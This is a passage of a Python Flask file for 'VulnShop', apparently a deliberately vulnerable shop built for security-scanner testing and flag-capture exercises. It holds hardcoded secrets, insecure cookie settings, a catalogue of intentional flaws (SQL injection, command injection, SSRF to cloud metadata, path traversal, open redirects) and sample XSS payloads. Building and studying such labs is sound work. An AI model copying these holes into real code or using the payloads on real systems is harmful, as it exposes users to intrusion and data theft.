from __future__ import annotations

import os
import re
import io
import time
import random
import sqlite3
import subprocess
import traceback
import hashlib
import pickle
import base64
import zipfile
import urllib.parse
import jwt
import requests
from contextlib import closing
from datetime import datetime, timedelta, timezone
from pathlib import Path

from flask import Flask, render_template, render_template_string, request, session, redirect, url_for, send_file, jsonify
from lxml import etree

from flags_data import BY_SLUG, FLAG_ROWS, derive_reset_token, flag_hash

app = Flask(__name__)
# Intentionally weak default; override with SECRET_KEY env var in production
app.config['SECRET_KEY'] = os.environ.get('SECRET_KEY', 'dev-secret-key-change-in-production')
app.config['CORS_ALLOW'] = True
# Deliberately insecure cookie flags so scanners flag missing HttpOnly/Secure/SameSite
app.config['SESSION_COOKIE_HTTPONLY'] = False
app.config['SESSION_COOKIE_SECURE'] = False
app.config['SESSION_COOKIE_SAMESITE'] = None
app.config['PREFERRED_URL_SCHEME'] = 'http'

DB_PATH = Path('/data/vulnshop.db')
FILES_DIR = Path('/app/files')

# Hardcoded API keys (intentional vulnerability)
API_KEYS = {
    'sk-1234567890abcdef': 'admin',
    'sk-0987654321fedcba': 'user',
    'super-secret-api-key-2024': 'admin'
}

# Weak JWT secret (should be strong)
JWT_SECRET = 'jwt-secret-key-hardcoded'


def get_db():
    """Open a connection. Always wrap in `closing()` - several endpoints raise
    mid-query by design (that is the SQL injection tell), and a bare
    conn.close() after the query would never run on those paths."""
    conn = sqlite3.connect(DB_PATH)
    conn.row_factory = sqlite3.Row
    return conn


def req_data():
    """Read params from a form or JSON body, whichever the client sent.

    `request.json` *raises* UnsupportedMediaType on non-JSON requests in
    Flask 2.3+, so the old `request.form.get(x) or request.json.get(x)` idiom
    turned every form-encoded POST into a 415 instead of reaching the route.
    """
    if request.form:
        return request.form
    return request.get_json(silent=True) or {}


def init_db():
    """Create any missing tables and backfill quest data.

    seed.py normally does all of this; this is the safety net for someone
    running `python app.py` directly, so it has to cover every table seed.py
    creates - including reset_tokens.
    """
    DB_PATH.parent.mkdir(parents=True, exist_ok=True)
    FILES_DIR.mkdir(parents=True, exist_ok=True)
    with closing(get_db()) as conn:
        _init_schema(conn)


def _init_schema(conn):
    conn.executescript("""
        CREATE TABLE IF NOT EXISTS users (
            id INTEGER PRIMARY KEY AUTOINCREMENT,
            username TEXT UNIQUE NOT NULL,
            password TEXT NOT NULL,
            email TEXT,
            is_admin BOOLEAN DEFAULT 0
        );
        CREATE TABLE IF NOT EXISTS products (
            id INTEGER PRIMARY KEY AUTOINCREMENT,
            name TEXT NOT NULL,
            description TEXT,
            price REAL NOT NULL,
            image_url TEXT
        );
        CREATE TABLE IF NOT EXISTS orders (
            id INTEGER PRIMARY KEY AUTOINCREMENT,
            user_id INTEGER NOT NULL,
            product_id INTEGER NOT NULL,
            quantity INTEGER DEFAULT 1,
            total REAL NOT NULL,
            created_at TIMESTAMP DEFAULT CURRENT_TIMESTAMP,
            FOREIGN KEY (user_id) REFERENCES users(id),
            FOREIGN KEY (product_id) REFERENCES products(id)
        );
        CREATE TABLE IF NOT EXISTS secrets (
            id INTEGER PRIMARY KEY AUTOINCREMENT,
            name TEXT NOT NULL,
            value TEXT NOT NULL
        );
        CREATE TABLE IF NOT EXISTS flags (
            id INTEGER PRIMARY KEY AUTOINCREMENT,
            slug TEXT UNIQUE NOT NULL,
            name TEXT NOT NULL,
            category TEXT NOT NULL,
            hint TEXT NOT NULL,
            flag_hash TEXT NOT NULL
        );
        CREATE TABLE IF NOT EXISTS submissions (
            id INTEGER PRIMARY KEY AUTOINCREMENT,
            player TEXT NOT NULL,
            flag_id INTEGER NOT NULL,
            submitted_at TIMESTAMP DEFAULT CURRENT_TIMESTAMP,
            UNIQUE(player, flag_id),
            FOREIGN KEY (flag_id) REFERENCES flags(id)
        );
        CREATE TABLE IF NOT EXISTS reset_tokens (
            email TEXT PRIMARY KEY,
            token TEXT NOT NULL
        );
    """)

    try:
        conn.execute('ALTER TABLE products ADD COLUMN image_url TEXT')
    except sqlite3.OperationalError:
        pass

    try:
        conn.execute('ALTER TABLE orders ADD COLUMN note TEXT')
    except sqlite3.OperationalError:
        pass

    try:
        for pid, url in PRODUCT_IMAGES.items():
            conn.execute('UPDATE products SET image_url = ? WHERE id = ? AND (image_url IS NULL OR image_url = "")', (url, pid))
    except Exception:
        pass

    # Backfill quest data if seed.py never ran. Each statement is idempotent
    # on its own, so a partially seeded DB still ends up complete.
    conn.executemany(
        'INSERT OR IGNORE INTO flags (slug, name, category, hint, flag_hash)'
        ' VALUES (?, ?, ?, ?, ?)',
        FLAG_ROWS
    )
    if conn.execute('SELECT COUNT(*) as c FROM secrets').fetchone()['c'] == 0:
        conn.executemany(
            'INSERT INTO secrets (name, value) VALUES (?, ?)',
            [
                ('sql_quest', BY_SLUG['sql_secrets']['flag']),
                ('admin_password_hint', 'admin123'),
            ]
        )
    conn.execute(
        'INSERT OR IGNORE INTO reset_tokens (email, token) VALUES (?, ?)',
        ('admin@vulnshop.local', derive_reset_token('admin@vulnshop.local'))
    )

    conn.commit()


PRODUCT_IMAGES = {
    1: 'https://images.unsplash.com/photo-1521572267360-ee0c2909d518?w=600&auto=format&fit=crop&q=80',
    2: 'https://images.unsplash.com/photo-1556905055-8f358a7a47b2?w=600&auto=format&fit=crop&q=80',
    3: 'https://images.unsplash.com/photo-1514432324607-a09d9b4aefdd?w=600&auto=format&fit=crop&q=80',
    4: 'https://images.unsplash.com/photo-1572375992501-4b0892d50c69?w=600&auto=format&fit=crop&q=80',
    5: 'https://images.unsplash.com/photo-1576871337622-98d48d1cf531?w=600&auto=format&fit=crop&q=80',
    6: 'https://images.unsplash.com/photo-1544816155-12df9643f363?w=600&auto=format&fit=crop&q=80',
    7: 'https://images.unsplash.com/photo-1614064641938-3bbee52942c7?w=600&auto=format&fit=crop&q=80',
    8: 'https://images.unsplash.com/photo-1518770660439-4636190af475?w=600&auto=format&fit=crop&q=80',
    9: 'https://images.unsplash.com/photo-1586350977771-b3b0abd50c82?w=600&auto=format&fit=crop&q=80',
    10: 'https://images.unsplash.com/photo-1588850561407-ed78c282e89b?w=600&auto=format&fit=crop&q=80',
    11: 'https://images.unsplash.com/photo-1617038220319-276d3cfab638?w=600&auto=format&fit=crop&q=80',
    12: 'https://images.unsplash.com/photo-1503342217505-b0a15ec3261c?w=600&auto=format&fit=crop&q=80',
}


@app.context_processor
def inject_stats():
    """Make counts and product images available to all templates."""
    with closing(get_db()) as conn:
        return {
            'total_products': conn.execute('SELECT COUNT(*) as c FROM products').fetchone()['c'],
            'total_users': conn.execute('SELECT COUNT(*) as c FROM users').fetchone()['c'],
            'total_orders': conn.execute('SELECT COUNT(*) as c FROM orders').fetchone()['c'],
            'product_images': PRODUCT_IMAGES,
        }


def get_lab_entries():
    """Lab endpoints for the security lab page."""
    return [
        {
            'method': 'GET',
            'title': 'SQL Injection',
            'what': 'The q parameter is concatenated into SQL with no binding.',
            'path': '/search?q=shirt',
        },
        {
            'method': 'GET',
            'title': 'Reflected XSS + SSTI',
            'what': 'User input rendered with Jinja2 without escaping.',
            'path': '/greet?name=guest',
        },
        {
            'method': 'GET',
            'title': 'Command Injection',
            'what': 'Host parameter passed to shell ping command.',
            'path': '/api/ping?host=127.0.0.1',
        },
        {
            'method': 'GET',
            'title': 'Path Traversal',
            'what': 'File parameter not sanitized for .. sequences.',
            'path': '/download?file=readme.txt',
        },
        {
            'method': 'GET',
            'title': 'Open Redirect',
            'what': 'URL parameter passed directly to redirect().',
            'path': '/redirect?url=/',
        },
        {
            'method': 'GET',
            'title': 'IDOR',
            'what': 'Order endpoint returns any order by id, no ownership check.',
            'path': '/api/orders/1',
        },
        {
            'method': 'POST',
            'title': 'XXE (XML External Entity)',
            'what': 'XML parser accepts external entity declarations.',
            'path': '/api/import',
        },
        {
            'method': 'GET',
            'title': 'SSRF (fetch any URL)',
            'what': 'No allowlist: http(s), file:// and cloud metadata 169.254.169.254.',
            'path': '/fetch?url=http://127.0.0.1:5000/health',
        },
        {
            'method': 'GET',
            'title': 'SSRF aliases',
            'what': 'Same sink under many param names scanners fuzz.',
            'path': '/api/ssrf?url=http://127.0.0.1:5000/health',
        },
        {
            'method': 'GET',
            'title': 'LFI / RFI',
            'what': 'Local file read with ../ allowed; http(s) refs fetched remotely.',
            'path': '/page?page=readme.txt',
        },
        {
            'method': 'GET',
            'title': 'Reflected XSS (raw)',
            'what': 'Input echoed with no escaping.',
            'path': '/reflect?input=guest',
        },
        {
            'method': 'GET',
            'title': 'RCE (command exec)',
            'what': 'cmd parameter passed to shell.',
            'path': '/api/exec?cmd=id',
        },
        {
            'method': 'GET',
            'title': 'Open Redirects',
            'what': 'Unvalidated redirects under several paths.',
            'path': '/go?url=/',
        },
        {
            'method': 'GET',
            'title': 'CSRF state change',
            'what': 'Password change via GET, no token.',
            'path': '/change-password?user=bob&password=hacked',
        },
        {
            'method': 'GET',
            'title': 'Blind SQLi (time-based)',
            'what': 'SLEEP()/BENCHMARK in id stall the response - timing oracle.',
            'path': '/api/blind?id=1',
        },
        {
            'method': 'GET',
            'title': 'Header SQLi',
            'what': 'X-Forwarded-For / User-Agent concatenated into SQL.',
            'path': '/api/track',
        },
        {
            'method': 'POST',
            'title': 'JWT kid SQLi',
            'what': 'JWT kid header interpolated into a key-lookup query.',
            'path': '/api/verify-kid',
        },
        {
            'method': 'GET',
            'title': 'HPP + JSONP XSS',
            'what': 'Repeated params joined into SQL; callback reflected as JS.',
            'path': '/api/user-jsonp?callback=showUser&id=1',
        },
        {
            'method': 'GET',
            'title': 'SSRF filter bypass',
            'what': 'Blocklist rejects literals, then decodes decimal/hex IPs and fetches.',
            'path': '/fetch2?url=http://127.0.0.1:5000/health',
        },
        {
            'method': 'GET',
            'title': 'Redirect validation bypass',
            'what': 'Naive http-block lets //evil.com through.',
            'path': '/go2?url=//example.com',
        },
        {
            'method': 'GET',
            'title': 'Schema + table dump',
            'what': 'Full DB schema and raw table access for sqlmap.',
            'path': '/api/schema',
        },
        {
            'method': 'GET',
            'title': 'Broken auth (enum/2FA/juggle)',
            'what': 'User enumeration, guessable 2FA, type-juggling login.',
            'path': '/api/enumerate?username=admin',
        },
        {
            'method': 'GET',
            'title': 'IDOR API keys + mass assignment',
            'what': "Anyone reads anyone's key; profile update sets is_admin.",
            'path': '/api/apikey?user=admin',
        },
        {
            'method': 'GET',
            'title': 'OAuth redirect theft',
            'what': 'redirect_uri never validated; code leaks to attacker domain.',
            'path': '/oauth/authorize?client_id=vulnshop&redirect_uri=https://example.com',
        },
        {
            'method': 'POST',
            'title': 'Zip Slip',
            'what': 'Archive members with ../ write outside the files dir.',
            'path': '/api/unzip',
        },
        {
            'method': 'GET',
            'title': 'Backup files + console',
            'what': 'database.sql, db.sqlite, app.py.bak and a PIN-shown console.',
            'path': '/database.sql',
        },
    ]


@app.route('/health')
def health():
    return {'status': 'ok'}, 200


@app.route('/robots.txt')
def robots():
    return ('User-agent: *\nDisallow: /admin\nDisallow: /backup.zip\nDisallow: /.env\n'
            'Disallow: /.git/config\nDisallow: /actuator/env\nDisallow: /config.json\n'
            'Disallow: /server-status\nDisallow: /graphql\nDisallow: /database.sql\n'
            'Disallow: /db.sqlite\nDisallow: /app.py.bak\nDisallow: /console\n'
            'Disallow: /oauth/authorize\n'), 200, {'Content-Type': 'text/plain'}


# Benign default params for GET routes in sitemap.xml
SITEMAP_DEFAULTS = {
    '/search': 'q=shirt',
    '/greet': 'name=guest',
    '/api/ping': 'host=127.0.0.1',
    '/download': 'file=readme.txt',
    '/redirect': 'url=/',
    '/api/orders/1': '',
    '/api/users': 'username=admin',
    '/api/user/1': '',
    '/api/files': 'dir=/app/files',
    '/api/admin-flag': 'token=test',
    '/fetch': 'url=http://127.0.0.1:5000/health',
    '/image': 'url=http://127.0.0.1:5000/health',
    '/avatar': 'url=http://127.0.0.1:5000/health',
    '/preview': 'url=http://127.0.0.1:5000/',
    '/thumbnail': 'url=http://127.0.0.1:5000/',
    '/webhook': 'callback=http://127.0.0.1:5000/health',
    '/proxy': 'url=http://127.0.0.1:5000/health',
    '/api/ssrf': 'url=http://127.0.0.1:5000/health',
    '/page': 'page=readme.txt',
    '/view': 'file=readme.txt',
    '/include': 'file=readme.txt',
    '/template': 'template=readme.txt',
    '/language': 'lang=en',
    '/reflect': 'input=guest',
    '/hello': 'name=guest',
    '/dom': 'xss=guest',
    '/api/exec': 'cmd=id',
    '/run': 'cmd=id',
    '/shell': 'cmd=id',
    '/api/nslookup': 'host=127.0.0.1',
    '/api/curl': 'url=http://127.0.0.1:5000/health',
    '/api/eval-get': 'code=1%2B1',
    '/api/xpath': 'user=admin',
    '/api/nosql': 'user=admin&pass=admin123',
    '/api/validate': 'input=aaa',
    '/api/log': 'msg=test',
    '/go': 'url=/',
    '/out': 'next=/',
    '/r': 'u=/',
    '/header': 'name=guest',
    '/api/host': '',
    '/api/coupon': 'code=ADMIN50',
    '/api/checkout': 'product_id=1&quantity=1',
    '/graphql': 'query={users{id}}',
    '/api/blind': 'id=1',
    '/api/track': '',
    '/api/hpp': 'user=admin',
    '/api/user-jsonp': 'callback=showUser&id=1',
    '/api/reflect-origin': '',
    '/fetch2': 'url=http://127.0.0.1:5000/health',
    '/go2': 'url=/',
    '/api/schema': '',
    '/api/tables': 'table=users',
    '/api/profile': 'user=alice',
    '/api/apikey': 'user=admin',
    '/api/enumerate': 'username=admin',
    '/api/2fa': 'code=0000',
    '/api/loose-login': 'user=admin&pass=admin123',
    '/api/token': '',
    '/oauth/authorize': 'client_id=vulnshop&redirect_uri=/',
    '/oauth/callback': 'code=test',
    '/api/ssi': 'msg=hello',
    '/database.sql': '',
    '/db.sqlite': '',
    '/app.py.bak': '',
    '/api/method-override': '',
    '/frame': '',
    '/api/compress': 'size=1',
    '/console': 'pin=123-456-789&cmd=id',
    '/api/stacktrace': 'input=1',
}


@app.route('/sitemap.xml')
def sitemap_xml():
    """XML sitemap for crawler discovery - lists all GET routes with benign defaults."""
    from flask import url_for
    base_url = request.url_root.rstrip('/')
    urls = []

    # Static routes with known benign params
    static_routes = [
        '/', '/search', '/greet', '/api/ping', '/download', '/redirect',
        '/admin', '/login', '/logout', '/orders', '/boom', '/sitemap',
        '/flags', '/leaderboard', '/.env', '/backup.zip', '/robots.txt', '/health',
        '/fetch', '/image', '/avatar', '/preview', '/thumbnail', '/webhook',
        '/proxy', '/api/ssrf', '/page', '/view', '/include', '/template',
        '/language', '/reflect', '/hello', '/dom', '/error', '/api/exec',
        '/run', '/shell', '/api/nslookup', '/api/curl', '/api/eval-get',
        '/api/xpath', '/api/nosql', '/api/validate', '/api/log',
        '/go', '/out', '/r', '/header', '/set-cookie', '/reset-link',
        '/api/host', '/api/coupon', '/api/checkout', '/api/stacktrace',
        '/change-password', '/transfer', '/promote', '/delete-account',
        '/.git/config', '/.git/HEAD', '/server-status', '/phpinfo.php',
        '/actuator/env', '/config.json', '/package.json', '/.DS_Store',
        '/crossdomain.xml', '/graphql', '/api/env', '/api/fixate',
        '/api/blind', '/api/track', '/api/hpp', '/api/user-jsonp',
        '/api/reflect-origin', '/fetch2', '/go2', '/api/schema', '/api/tables',
        '/api/profile', '/api/apikey', '/api/enumerate', '/api/2fa',
        '/api/loose-login', '/api/token', '/oauth/authorize', '/oauth/callback',
        '/api/ssi', '/database.sql', '/db.sqlite', '/app.py.bak',
        '/api/method-override', '/frame', '/api/compress', '/console',
    ]

    for route in static_routes:
        params = SITEMAP_DEFAULTS.get(route, '')
        url = f'{base_url}{route}'
        if params:
            url += f'?{params}'
        urls.append(f'  <url><loc>{url.replace("&", "&amp;")}</loc></url>')

    # Dynamic routes with example IDs
    dynamic_examples = {
        '/product/<int:product_id>': 1,
        '/api/orders/<int:order_id>': 1,
        '/api/user/<user_id>': 1,
    }
    for route, example_id in dynamic_examples.items():
        url = f'{base_url}{route.replace("<int:product_id>", str(example_id)).replace("<int:order_id>", str(example_id)).replace("<user_id>", str(example_id))}'
        urls.append(f'  <url><loc>{url}</loc></url>')

    # API GET endpoints
    api_get_routes = [
        '/api/users', '/api/user/1', '/api/files', '/api/comments',
        '/api/debug', '/api/leaderboard', '/api/admin-flag',
        '/fetch', '/image', '/avatar', '/preview', '/thumbnail', '/webhook',
        '/proxy', '/api/ssrf', '/page', '/view', '/include', '/reflect',
        '/api/exec', '/run', '/api/xpath', '/api/nosql', '/go', '/graphql',
        '/api/env', '/api/coupon', '/actuator/env', '/config.json',
        '/api/blind', '/api/hpp', '/api/user-jsonp', '/api/schema',
        '/api/tables', '/api/profile', '/api/apikey', '/api/enumerate',
        '/api/2fa', '/api/loose-login', '/api/token', '/fetch2', '/go2',
        '/api/ssi', '/database.sql', '/frame', '/console',
    ]
    for route in api_get_routes:
        params = SITEMAP_DEFAULTS.get(route, '')
        url = f'{base_url}{route}'
        if params:
            url += f'?{params}'
        urls.append(f'  <url><loc>{url.replace("&", "&amp;")}</loc></url>')

    xml = f'''<?xml version="1.0" encoding="UTF-8"?>
<urlset xmlns="http://www.sitemaps.org/schemas/sitemap/0.9">
{chr(10).join(urls)}
</urlset>'''
    return xml, 200, {'Content-Type': 'application/xml'}


# ===== OpenAPI 3.0 Spec =====

def _build_openapi_spec():
    """Build OpenAPI 3.0 spec for all routes in VulnShop."""
    spec = {
        'openapi': '3.0.3',
        'info': {
            'title': 'VulnShop API',
            'version': '1.0.0',
            'description': 'VulnShop - deliberately vulnerable target for security scanning',
            'contact': {'email': 'admin@vulnshop.local'},
        },
        'servers': [
            {'url': 'http://127.0.0.1:5000', 'description': 'Local development'},
        ],
        'paths': {
            # === GET ENDPOINTS ===
            '/': {
                'get': {
                    'summary': 'Home page',
                    'description': 'VulnShop storefront',
                    'responses': {
                        '200': {'description': 'OK'}
                    }
                }
            },
            '/health': {
                'get': {
                    'summary': 'Health check',
                    'responses': {'200': {'description': 'OK', 'content': {'application/json': {'schema': {'type': 'object', 'properties': {'status': {'type': 'string'}}}}}}}
                }
            },
            '/robots.txt': {
                'get': {
                    'summary': 'Robots.txt',
                    'responses': {
                        '200': {'description': 'Robots.txt', 'content': {'text/plain': {'schema': {'type': 'string'}}}}
                    }
                }
            },
            '/sitemap': {
                'get': {
                    'summary': 'Security lab sitemap',
                    'description': 'List of all vulnerable endpoints for testing',
                    'responses': {
                        '200': {'description': 'OK', 'content': {'text/html': {'schema': {'type': 'string'}}}}
                    }
                }
            },
            '/sitemap.xml': {
                'get': {
                    'summary': 'XML sitemap',
                    'description': 'Standard sitemap with all GET routes and benign params',
                    'responses': {
                        '200': {'description': 'OK', 'content': {'application/xml': {'schema': {'type': 'string'}}}}
                    }
                }
            },
            '/search': {
                'get': {
                    'summary': 'Search products',
                    'description': 'Search products by name or description. SQL injection vulnerability: q parameter concatenated into SQL query.',
                    'parameters': [
                        {'name': 'q', 'in': 'query', 'required': False, 'schema': {'type': 'string'}, 'example': 'shirt'},
                    ],
                    'responses': {
                        '200': {'description': 'OK', 'content': {'application/json': {'schema': {'type': 'object', 'properties': {'products': {'type': 'array', 'items': {'type': 'object'}}}, 'total': {'type': 'integer'}}}}}
                    }
                }
            },
            '/product/<int:product_id>': {
                'get': {
                    'summary': 'Get product by ID',
                    'description': 'Retrieve product details by ID',
                    'parameters': [
                        {'name': 'product_id', 'in': 'path', 'required': True, 'schema': {'type': 'integer'}, 'example': 1},
                    ],
                    'responses': {'200': {'description': 'OK', 'content': {'application/json': {'schema': {'type': 'object', 'properties': {'id': {'type': 'integer'}, 'name': {'type': 'string'}, 'description': {'type': 'string'}, 'price': {'type': 'number'}, 'image_url': {'type': 'string'}}}}}}}
                }
            },
            '/greet': {
                'get': {
                    'summary': 'Greeting page (Reflected XSS + SSTI)',
                    'description': 'Renders user input in Jinja2 template. Reflected XSS + SSTI vulnerability: user input passed to render_template_string.',
                    'parameters': [
                        {'name': 'name', 'in': 'query', 'required': False, 'schema': {'type': 'string'}, 'example': 'guest'},
                    ],
                    'responses': {
                        '200': {'description': 'OK'}
                    }
                }
            },
            '/api/ping': {
                'get': {
                    'summary': 'Ping endpoint (Command Injection)',
                    'description': 'Ping a host via subprocess. Command injection vulnerability: host parameter passed to shell command without escaping.',
                    'parameters': [
                        {'name': 'host', 'in': 'query', 'required': False, 'schema': {'type': 'string'}, 'example': '127.0.0.1'},
                    ],
                    'responses': {'200': {'description': 'OK', 'content': {'application/json': {'schema': {'type': 'object', 'properties': {'host': {'type': 'string'}, 'output': {'type': 'string'}, 'status': {'type': 'string'}}}}}}}
                }
            },
            '/download': {
                'get': {
                    'summary': 'Download file (Path Traversal)',
                    'description': 'Download a file from /app/files. Path traversal vulnerability: file parameter not sanitized for .. sequences.',
                    'parameters': [
                        {'name': 'file', 'in': 'query', 'required': False, 'schema': {'type': 'string'}, 'example': 'readme.txt'},
                    ],
                    'responses': {
                        '200': {'description': 'OK', 'content': {'application/octet-stream': {'schema': {'type': 'string'}}}}
                    }
                }
            },
            '/redirect': {
                'get': {
                    'summary': 'Open redirect endpoint',
                    'description': 'Redirects to a URL. Open redirect vulnerability: URL parameter passed to redirect() without validation.',
                    'parameters': [
                        {'name': 'url', 'in': 'query', 'required': False, 'schema': {'type': 'string'}, 'example': '/'},
                    ],
                    'responses': {
                        '302': {'description': 'Found'}
                    }
                }
            },
            '/admin': {
                'get': {
                    'summary': 'Admin panel',
                    'description': 'Admin dashboard with no authentication. IDOR: returns any user/order without checking ownership.',
                    'responses': {
                        '200': {'description': 'OK'}
                    }
                }
            },
            '/api/orders/<int:order_id>': {
                'get': {
                    'summary': 'Get order by ID (IDOR)',
                    'description': 'IDOR vulnerability: returns any order by ID without ownership check.',
                    'parameters': [
                        {'name': 'order_id', 'in': 'path', 'required': True, 'schema': {'type': 'integer'}, 'example': 1},
                    ],
                    'responses': {'200': {'description': 'OK', 'content': {'application/json': {'schema': {'type': 'object'}}}}}
                }
            },
            '/login': {
                'get': {
                    'summary': 'Login page',
                    'responses': {
                        '200': {'description': 'OK'}
                    }
                }
            },
            '/logout': {
                'get': {
                    'summary': 'Logout',
                    'responses': {
                        '302': {'description': 'Found'}
                    }
                }
            },
            '/orders': {
                'get': {
                    'summary': 'View orders',
                    'description': 'Orders page requires login. Returns user orders.',
                    'responses': {
                        '200': {'description': 'OK'}
                    }
                }
            },
            '/boom': {
                'get': {
                    'summary': 'Stack trace disclosure',
                    'description': 'Intentional error that reveals full Python traceback. Missing production error handler.',
                    'responses': {
                        '500': {'description': 'Internal Server Error'}
                    }
                }
            },
            '/api/users': {
                'get': {
                    'summary': 'List users (SQL Injection)',
                    'description': 'SQL injection vulnerability: username parameter concatenated into SQL query. Also vulnerable to column name injection via type param.',
                    'parameters': [
                        {'name': 'username', 'in': 'query', 'required': False, 'schema': {'type': 'string'}, 'example': 'admin'},
                        {'name': 'type', 'in': 'query', 'required': False, 'schema': {'type': 'string'}, 'example': 'username'},
                    ],
                    'responses': {'200': {'description': 'OK', 'content': {'application/json': {'schema': {'type': 'object', 'properties': {'users': {'type': 'array', 'items': {'type': 'object'}}, 'total': {'type': 'integer'}}}}}}}
                }
            },
            '/api/user/<int:user_id>': {
                'get': {
                    'summary': 'Get user by ID (IDOR)',
                    'description': 'IDOR vulnerability: returns any user by ID without authorization check.',
                    'parameters': [
                        {'name': 'user_id', 'in': 'path', 'required': True, 'schema': {'type': 'integer'}, 'example': 1},
                    ],
                    'responses': {'200': {'description': 'OK', 'content': {'application/json': {'schema': {'type': 'object'}}}}}
                }
            },
            '/api/files': {
                'get': {
                    'summary': 'List files (Directory Traversal)',
                    'description': 'Directory listing vulnerability: dir parameter vulnerable to path traversal. Returns all files in the directory.',
                    'parameters': [
                        {'name': 'dir', 'in': 'query', 'required': False, 'schema': {'type': 'string'}, 'example': '/app/files'},
                    ],'responses': {'200': {'description': 'OK', 'content': {'application/json': {'schema': {'type': 'object', 'properties': {'directory': {'type': 'string'}, 'files': {'type': 'array', 'items': {'type': 'string'}}}}}}}}}
            },
            '/api/comments': {
                'get': {
                    'summary': 'List comments (Stored XSS)',
                    'description': 'Stored XSS: comments stored without sanitization. Also supports POST to add comments.',
                    'parameters': [
                        {'name': 'comment', 'in': 'query', 'required': False, 'schema': {'type': 'string'}, 'example': '<img src=x onerror=alert(\'XSS\')>'}
                    ],'responses': {'200': {'description': 'OK', 'content': {'application/json': {'schema': {'type': 'object', 'properties': {'comments': {'type': 'array', 'items': {'type': 'string'}}}}}}}}
                },
                'post': {
                    'summary': 'Add comment (Stored XSS)',
                    'description': 'POST to add a comment without sanitization.',
                    'content': {'application/json': {'schema': {'type': 'object', 'properties': {'comment': {'type': 'string'}}}}},
                    'responses': {
                        '200': {'description': 'OK'}
                    }
                }
            },
            '/api/debug': {
                'get': {
                    'summary': 'Debug info (Information Disclosure)',
                    'description': 'Information disclosure endpoint exposing SECRET_KEY, JWT_SECRET, API_KEYS, database paths, and environment variables.',
                    'responses': {
                        '200': {'description': 'OK'}
                    }
                }
            },
            '/flags': {
                'get': {
                    'summary': 'Quest flags list',
                    'description': 'Lists all quest flags with their hints.','responses': {'200': {'description': 'OK', 'content': {'application/json': {'schema': {'type': 'object', 'properties': {'quests': {'type': 'array', 'items': {'type': 'object'}}}}}}}}}
            },
            '/fetch': {
                'get': {
                    'summary': 'Fetch URL (SSRF)',
                    'description': 'SSRF: fetches any user-supplied URL incl. file:// and 169.254.169.254 with no validation.',
                    'parameters': [
                        {'name': 'url', 'in': 'query', 'required': False, 'schema': {'type': 'string'}, 'example': 'http://127.0.0.1:5000/health'},
                    ],
                    'responses': {'200': {'description': 'OK'}}
                }
            },
            '/api/ssrf': {
                'get': {
                    'summary': 'SSRF sink (all param names)',
                    'description': 'SSRF accepting url/u/uri/src/dest/redirect/next/path/host/callback params, GET or POST.',
                    'parameters': [
                        {'name': 'url', 'in': 'query', 'required': False, 'schema': {'type': 'string'}, 'example': 'http://127.0.0.1:5000/health'},
                    ],
                    'responses': {'200': {'description': 'OK'}}
                },
                'post': {
                    'summary': 'SSRF sink (POST)',
                    'responses': {'200': {'description': 'OK'}}
                }
            },
            '/page': {
                'get': {
                    'summary': 'Include page (LFI/RFI)',
                    'description': 'Local file inclusion with ../ allowed; http(s) refs fetched remotely.',
                    'parameters': [
                        {'name': 'page', 'in': 'query', 'required': False, 'schema': {'type': 'string'}, 'example': 'readme.txt'},
                    ],
                    'responses': {'200': {'description': 'OK'}}
                }
            },
            '/reflect': {
                'get': {
                    'summary': 'Reflect input (XSS)',
                    'description': 'Reflected XSS: input echoed with no escaping.',
                    'parameters': [
                        {'name': 'input', 'in': 'query', 'required': False, 'schema': {'type': 'string'}, 'example': '<script>alert(1)</script>'},
                    ],
                    'responses': {'200': {'description': 'OK'}}
                }
            },
            '/api/exec': {
                'get': {
                    'summary': 'Exec command (RCE)',
                    'description': 'Command injection: cmd passed to shell.',
                    'parameters': [
                        {'name': 'cmd', 'in': 'query', 'required': False, 'schema': {'type': 'string'}, 'example': 'id'},
                    ],
                    'responses': {'200': {'description': 'OK'}}
                }
            },
            '/go': {
                'get': {
                    'summary': 'Open redirect',
                    'parameters': [
                        {'name': 'url', 'in': 'query', 'required': False, 'schema': {'type': 'string'}, 'example': '/'},
                    ],
                    'responses': {'302': {'description': 'Found'}}
                }
            },
            '/graphql': {
                'get': {
                    'summary': 'GraphQL (introspection on, no auth)',
                    'parameters': [
                        {'name': 'query', 'in': 'query', 'required': False, 'schema': {'type': 'string'}, 'example': '{users{id}}'},
                    ],
                    'responses': {'200': {'description': 'OK'}}
                },
                'post': {
                    'summary': 'GraphQL query',
                    'responses': {'200': {'description': 'OK'}}
                }
            },
            '/api/blind': {
                'get': {
                    'summary': 'User lookup (time-based blind SQLi)',
                    'description': 'SLEEP()/BENCHMARK in id stall the response - timing oracle.',
                    'parameters': [
                        {'name': 'id', 'in': 'query', 'required': False, 'schema': {'type': 'string'}, 'example': '1'},
                    ],
                    'responses': {'200': {'description': 'OK'}}
                }
            },
            '/api/track': {
                'get': {
                    'summary': 'Visit tracker (header SQLi)',
                    'description': 'X-Forwarded-For / User-Agent concatenated into SQL.',
                    'responses': {'200': {'description': 'OK'}}
                }
            },
            '/api/hpp': {
                'get': {
                    'summary': 'User lookup (HPP SQLi)',
                    'description': 'Repeated user params joined into SQL.',
                    'parameters': [
                        {'name': 'user', 'in': 'query', 'required': False, 'schema': {'type': 'string'}, 'example': 'admin'},
                    ],
                    'responses': {'200': {'description': 'OK'}}
                }
            },
            '/api/user-jsonp': {
                'get': {
                    'summary': 'User lookup (JSONP XSS)',
                    'description': 'callback reflected unescaped as executable JS.',
                    'parameters': [
                        {'name': 'callback', 'in': 'query', 'required': False, 'schema': {'type': 'string'}, 'example': 'showUser'},
                        {'name': 'id', 'in': 'query', 'required': False, 'schema': {'type': 'string'}, 'example': '1'},
                    ],
                    'responses': {'200': {'description': 'OK'}}
                }
            },
            '/fetch2': {
                'get': {
                    'summary': 'Fetch URL (SSRF filter bypass)',
                    'description': 'Naive blocklist bypass: decodes decimal/hex/octal IPs then fetches.',
                    'parameters': [
                        {'name': 'url', 'in': 'query', 'required': False, 'schema': {'type': 'string'}, 'example': 'http://127.0.0.1:5000/health'},
                    ],
                    'responses': {'200': {'description': 'OK'}}
                }
            },
            '/go2': {
                'get': {
                    'summary': 'Redirect (validation bypass)',
                    'description': 'Naive http-block lets //evil.com through.',
                    'parameters': [
                        {'name': 'url', 'in': 'query', 'required': False, 'schema': {'type': 'string'}, 'example': '//example.com'},
                    ],
                    'responses': {'302': {'description': 'Found'}}
                }
            },
            '/api/schema': {
                'get': {
                    'summary': 'DB schema dump',
                    'description': 'Full table + column names for SQLi tooling.',
                    'responses': {'200': {'description': 'OK'}}
                }
            },
            '/api/tables': {
                'get': {
                    'summary': 'Table read (table-name SQLi)',
                    'parameters': [
